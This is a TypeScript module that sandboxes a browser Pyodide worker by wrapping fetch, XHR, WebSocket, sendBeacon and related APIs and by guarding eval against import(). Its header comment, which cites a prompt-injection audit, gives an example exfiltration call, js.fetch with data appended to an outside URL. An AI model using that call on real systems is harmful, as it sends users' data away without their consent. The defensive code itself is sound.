// The Python worker's network lock (AI prompt-injection audit 2026-12-03, item 2). Code a user runs
// in a Python tab sees the worker's whole JavaScript scope through `import js`, and `lab.sql()` hands
// it any table, so without a lock one `js.fetch('https://…?d=' + data)` sends the data away. The
// worker calls lockNetwork before Pyodide starts and lockEval once it has started:
// - every way a worker can reach the network is wrapped: fetch, XMLHttpRequest, importScripts,
//   WebSocket, EventSource, WebTransport, sendBeacon, Cache.add, FontFace, and nested workers
//   (a blob: worker would be a fresh scope with the real fetch);
// - what stays allowed: this site's own origin, blob: and data: URLs (never leave the browser), and
//   the exact places Pyodide's packages come from (the site's pyodide/ folder, or jsDelivr's folder
//   of this Pyodide version and the pinned seaborn wheel when the site doesn't serve them), so
//   matplotlib and seaborn still load on their first import;
// - `import()` can't be wrapped, so code built from a string that names `import` is refused: eval,
//   the Function constructors, setTimeout/setInterval with a string. None of Pyodide's packages
//   evaluates such code (checked: no EM_JS or EM_ASM in their .so files).
// Pure: it works on whatever scope it is given (the worker's `self`, or a stand-in in tests).

export const NETWORK_BLOCKED = 'Lab blocks network access from Python: your data stays in this browser.'

export interface NetworkAllow {
  /** this site's origin (location.origin of the worker) */
  origin: string
  /** URL prefixes Pyodide may load from: a folder ending in "/" or one exact file */
  prefixes: string[]
}

/** Whether a URL may be fetched from the worker. Relative URLs are read against `base`. */
export function allowedUrl(url: string, base: string, allow: NetworkAllow): boolean {
  let u: URL
  try {
    u = new URL(url, base)
  } catch {
    return false
  }
  if (u.protocol === 'blob:' || u.protocol === 'data:') return true
  if (u.protocol !== 'https:' && u.protocol !== 'http:') return false
  if (u.origin === allow.origin) return true
  return allow.prefixes.some((p) => (p.endsWith('/') ? u.href.startsWith(p) : u.href === p || u.href.startsWith(`${p}?`) || u.href.startsWith(`${p}#`)))
}

/** The error a refused call gives; Python shows it as `JsException: Error: Lab blocks …`. */
export function blocked(what?: string): Error {
  return new Error(what ? `${NETWORK_BLOCKED} (${what})` : NETWORK_BLOCKED)
}

function hostOf(url: string, base: string): string {
  try {
    return new URL(url, base).host || url
  } catch {
    return url
  }
}

const urlOf = (input: unknown): string => (typeof input === 'string' ? input : input instanceof URL ? input.href : input && typeof input === 'object' && 'url' in input ? String((input as { url: unknown }).url) : String(input))

/** A constructor that always refuses, named like the one it replaces. */
function refusing(name: string) {
  const f = function () {
    throw blocked(name)
  }
  Object.defineProperty(f, 'name', { value: name })
  return f
}

// eslint-disable-next-line @typescript-eslint/no-explicit-any
type Scope = any

/** The names lockNetwork replaced on the scope, for a test to check. */
export const LOCKED_NAMES = ['fetch', 'XMLHttpRequest.open', 'importScripts', 'WebSocket', 'EventSource', 'WebTransport', 'Worker', 'SharedWorker', 'navigator.sendBeacon', 'Cache.add', 'FontFace'] as const

/** Wraps the scope's network APIs so only `allow` can be reached. Safe to call once per scope. */
export function lockNetwork(scope: Scope, allow: NetworkAllow, base: string = allow.origin + '/'): void {
  if (scope.__labNetworkLocked) return
  const ok = (url: string) => allowedUrl(url, base, allow)

  if (typeof scope.fetch === 'function') {
    const realFetch = scope.fetch
    scope.fetch = function fetch(input: unknown, init?: unknown) {
      const url = urlOf(input)
      if (!ok(url)) return Promise.reject(blocked(hostOf(url, base)))
      return realFetch.call(scope, input, init)
    }
  }
  const xhr = scope.XMLHttpRequest?.prototype
  if (xhr && typeof xhr.open === 'function') {
    const realOpen = xhr.open
    xhr.open = function open(this: unknown, method: string, url: unknown, ...rest: unknown[]) {
      const u = urlOf(url)
      if (!ok(u)) throw blocked(hostOf(u, base))
      return realOpen.call(this, method, url, ...rest)
    }
  }
  if (typeof scope.importScripts === 'function') {
    const realImport = scope.importScripts
    scope.importScripts = function importScripts(...urls: unknown[]) {
      for (const u of urls.map(urlOf)) if (!ok(u)) throw blocked(hostOf(u, base))
      return realImport.apply(scope, urls)
    }
  }
  for (const name of ['WebSocket', 'EventSource', 'WebTransport', 'Worker', 'SharedWorker', 'FontFace'])
    if (name in scope) scope[name] = refusing(name)
  const nav = scope.navigator
  if (nav && typeof nav.sendBeacon === 'function')
    try {
      Object.defineProperty(nav, 'sendBeacon', { value: refusing('sendBeacon'), configurable: true })
    } catch {
      /* a navigator that won't take it: nothing to wrap */
    }
  const cache = scope.Cache?.prototype
  if (cache) {
    if (typeof cache.add === 'function') cache.add = refusing('Cache.add')
    if (typeof cache.addAll === 'function') cache.addAll = refusing('Cache.addAll')
  }
  Object.defineProperty(scope, '__labNetworkLocked', { value: true })
}

/** Whether JavaScript built from a string could reach the network: `import(…)` can't be wrapped. */
export const evalCanImport = (code: string) => /\bimport\b/.test(code)

/**
 * Refuses JavaScript built from strings that could `import()` from anywhere: eval, the Function
 * constructors (also reached as any function's `.constructor`), and setTimeout/setInterval with a
 * string. Called after Pyodide has started. Other strings still run (as an indirect eval).
 */
export function lockEval(scope: Scope): void {
  if (scope.__labEvalLocked) return
  const realEval = scope.eval
  if (typeof realEval === 'function')
    scope.eval = function evalGuard(code: unknown) {
      if (typeof code === 'string' && evalCanImport(code)) throw blocked('import() in eval')
      return realEval(code)
    }
  const Fn = scope.Function as FunctionConstructor
  const kinds: [string, object][] = [['Function', Fn.prototype]]
  for (const [name, src] of [
    ['AsyncFunction', 'return async function () {}'],
    ['GeneratorFunction', 'return function* () {}'],
    ['AsyncGeneratorFunction', 'return async function* () {}'],
  ] as const)
    kinds.push([name, Object.getPrototypeOf(new Fn(src)())])
  for (const [name, proto] of kinds) {
    const Real = (proto as { constructor: (...a: string[]) => unknown }).constructor
    const guard = function (...args: string[]) {
      if (args.some((a) => evalCanImport(String(a)))) throw blocked(`import() in ${name}`)
      return Real(...args)
    }
    Object.defineProperty(guard, 'name', { value: name })
    guard.prototype = proto
    Object.defineProperty(proto, 'constructor', { value: guard, writable: true, configurable: true })
    if (name === 'Function') scope.Function = guard
  }
  for (const name of ['setTimeout', 'setInterval']) {
    const real = scope[name]
    if (typeof real !== 'function') continue
    scope[name] = function (handler: unknown, ...rest: unknown[]) {
      if (typeof handler === 'string') throw blocked(`${name} with a string`)
      return real.call(scope, handler, ...rest)
    }
  }
  Object.defineProperty(scope, '__labEvalLocked', { value: true })
}
